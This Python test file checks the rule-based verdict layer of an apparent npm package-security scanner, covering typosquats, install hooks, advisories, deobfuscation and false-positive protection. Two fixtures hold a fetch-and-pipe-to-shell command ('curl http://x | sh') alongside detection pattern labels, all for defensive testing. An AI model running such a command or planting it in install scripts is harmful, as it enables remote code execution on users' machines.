"""Tests for the deterministic scoring / verdict layer.

No LLM here: signals map to ALLOW / FLAG / BLOCK by rules alone, so verdicts are
reproducible and measurable. Two principles the council insisted on are encoded:
BLOCK only on unambiguous conjunctions (never a single weak signal), and popular
established packages are protected from false positives even when they ship
scary-but-benign things (postinstall builds, minified code).
"""

from datetime import datetime, timedelta, timezone

from signals.base import Signal
from verdict import build_verdict


def _sig(name, value, error=None):
    return Signal(name=name, source="test", value=value, error=error)


def _iso_days_ago(days):
    return (datetime.now(timezone.utc) - timedelta(days=days)).isoformat()


# --- Hard-rule BLOCKs (conjunctive, deterministic) -------------------------

def test_runs_remote_code_is_a_hard_block():
    signals = [_sig("install_scripts", {
        "has_install_hooks": True, "runs_remote_code": True,
        "suspicious_patterns": ["remote_fetch", "pipe_to_shell"],
        "hooks": {"postinstall": "curl http://x | sh"}, "inspected_scripts": [],
    })]

    v = build_verdict("npm", "evil", "1.0.0", signals)

    assert v.decision == "BLOCK"
    assert v.decided_by == "rule"
    assert v.confidence == "high"


def test_osv_known_malicious_is_a_hard_block():
    signals = [_sig("osv_advisories", {"vuln_count": 1, "ids": ["MAL-2024-1"], "malicious": True})]

    v = build_verdict("npm", "evil", "1.0.0", signals)

    assert v.decision == "BLOCK"
    assert v.decided_by == "rule"


def test_decoded_remote_code_is_a_hard_block():
    # A hidden payload that decodes to fetch-and-execute is unambiguous malware,
    # even though the plaintext install_scripts scan saw nothing (encoded blob).
    signals = [
        _sig("install_scripts", {"has_install_hooks": True, "runs_remote_code": False,
                                 "suspicious_patterns": ["base64_decode", "eval_exec"]}),
        _sig("deobfuscate", {"reveals_remote_code": True, "decoded_findings": [
            {"file": "build.js", "encoding": "base64",
             "preview": "curl http://x | sh", "patterns": ["remote_fetch", "execute"]}]}),
    ]

    v = build_verdict("npm", "evil", "1.0.0", signals)

    assert v.decision == "BLOCK"
    assert v.decided_by == "rule"
    assert v.confidence == "high"


def test_deobfuscate_that_reveals_nothing_does_not_block():
    signals = [_sig("deobfuscate", {"reveals_remote_code": False, "decoded_findings": []})]

    v = build_verdict("npm", "left-pad", "1.3.0", signals)

    assert v.decision != "BLOCK"


# --- False-positive protection for established packages --------------------

def test_established_package_with_benign_install_hook_is_allowed():
    # esbuild-like: huge downloads, a postinstall that builds a native binary,
    # minified/obfuscated-looking bundle -- but NOT runs_remote_code. Must ALLOW.
    signals = [
        _sig("downloads", {"last_week": 5_000_000, "last_month": 20_000_000,
                            "recent_vs_prior_ratio": 1.0, "spiked_from_zero": False, "no_data": False}),
        _sig("install_scripts", {"has_install_hooks": True, "runs_remote_code": False,
                                 "suspicious_patterns": [], "hooks": {"postinstall": "node install.js"},
                                 "inspected_scripts": ["install.js"]}),
        _sig("scan_contents", {"network_calls": True, "obfuscation": True, "credential_access": False,
                               "minified_code": True, "flags": ["network_calls", "obfuscation", "minified_code"],
                               "files_scanned": 40}),
    ]

    v = build_verdict("npm", "esbuild", "0.19.0", signals)

    assert v.decision == "ALLOW"
    assert v.confidence == "high"


# --- FLAG on suspicious combinations for non-established packages ----------

def test_typosquat_on_an_unknown_package_flags():
    signals = [
        _sig("typosquat", {"nearest": "express", "distance": 1, "distance_ratio": 0.12,
                           "is_known_popular": False, "suspicious": True}),
        _sig("downloads", {"last_week": 5, "last_month": 20, "recent_vs_prior_ratio": None,
                           "spiked_from_zero": False, "no_data": False}),
    ]

    v = build_verdict("npm", "expresss", "1.0.0", signals)

    assert v.decision == "FLAG"


def test_brand_new_low_download_package_with_install_hook_flags():
    signals = [
        _sig("registry_metadata", {"first_published": _iso_days_ago(3), "version_count": 1,
                                   "maintainers": ["nobody"], "deprecated": False,
                                   "requested_version_exists": True, "repository_url": None}),
        _sig("downloads", {"last_week": 4, "last_month": 4, "recent_vs_prior_ratio": None,
                           "spiked_from_zero": False, "no_data": False}),
        _sig("install_scripts", {"has_install_hooks": True, "runs_remote_code": False,
                                 "suspicious_patterns": [], "hooks": {"postinstall": "node a.js"},
                                 "inspected_scripts": ["a.js"]}),
    ]

    v = build_verdict("npm", "totally-new-thing", "1.0.0", signals)

    assert v.decision == "FLAG"


# --- ALLOW and confidence ---------------------------------------------------

def test_clean_established_package_allows_with_high_confidence():
    signals = [
        _sig("registry_metadata", {"first_published": _iso_days_ago(2000), "version_count": 30,
                                   "maintainers": ["a", "b"], "deprecated": False,
                                   "requested_version_exists": True, "repository_url": "https://github.com/x/y"}),
        _sig("downloads", {"last_week": 2_000_000, "last_month": 8_000_000, "recent_vs_prior_ratio": 1.0,
                           "spiked_from_zero": False, "no_data": False}),
        _sig("osv_advisories", {"vuln_count": 0, "ids": [], "malicious": False}),
        _sig("install_scripts", {"has_install_hooks": False, "runs_remote_code": False,
                                 "suspicious_patterns": [], "hooks": {}, "inspected_scripts": []}),
        _sig("scan_contents", {"network_calls": False, "obfuscation": False, "credential_access": False,
                               "minified_code": False, "flags": [], "files_scanned": 5}),
    ]

    v = build_verdict("npm", "lodash", "4.17.21", signals)

    assert v.decision == "ALLOW"
    assert v.confidence == "high"


def test_old_but_unused_typosquat_is_not_treated_as_established():
    # A squatter can be years old yet have ~0 downloads. Age alone must not confer
    # "established" standing, or the typosquat check is skipped and it ALLOWs.
    signals = [
        _sig("registry_metadata", {"first_published": _iso_days_ago(3000), "version_count": 1,
                                   "maintainers": ["x"], "deprecated": False,
                                   "requested_version_exists": True, "repository_url": None}),
        _sig("downloads", {"last_week": 3, "last_month": 9, "recent_vs_prior_ratio": None,
                           "spiked_from_zero": False, "no_data": False}),
        _sig("typosquat", {"nearest": "express", "distance": 1, "distance_ratio": 0.12,
                           "is_known_popular": False, "suspicious": True}),
    ]

    v = build_verdict("npm", "expresss", "1.0.0", signals)

    assert v.decision == "FLAG"


def test_a_malformed_non_dict_signal_value_does_not_crash():
    # build_verdict is a public entry point and Signal.value is typed Any; a
    # truthy non-dict value must degrade gracefully, not raise.
    signals = [_sig("downloads", [1, 2, 3]), _sig("scan_contents", "oops")]

    v = build_verdict("npm", "weird", "1.0.0", signals)

    assert v.decision in ("ALLOW", "FLAG", "BLOCK")


def test_empty_signal_list_flags_insufficient_evidence():
    v = build_verdict("npm", "nothing", "1.0.0", [])

    assert v.decision == "FLAG"
    assert v.confidence == "low"


def test_insufficient_evidence_flags_with_low_confidence():
    # Every signal failed (network down): cannot clear a package, so it is a FLAG
    # with low confidence, never a crash and never a false ALLOW.
    signals = [
        _sig("registry_metadata", None, error="connection refused"),
        _sig("downloads", None, error="connection refused"),
    ]

    v = build_verdict("npm", "mystery", "1.0.0", signals)

    assert v.decision == "FLAG"
    assert v.confidence == "low"
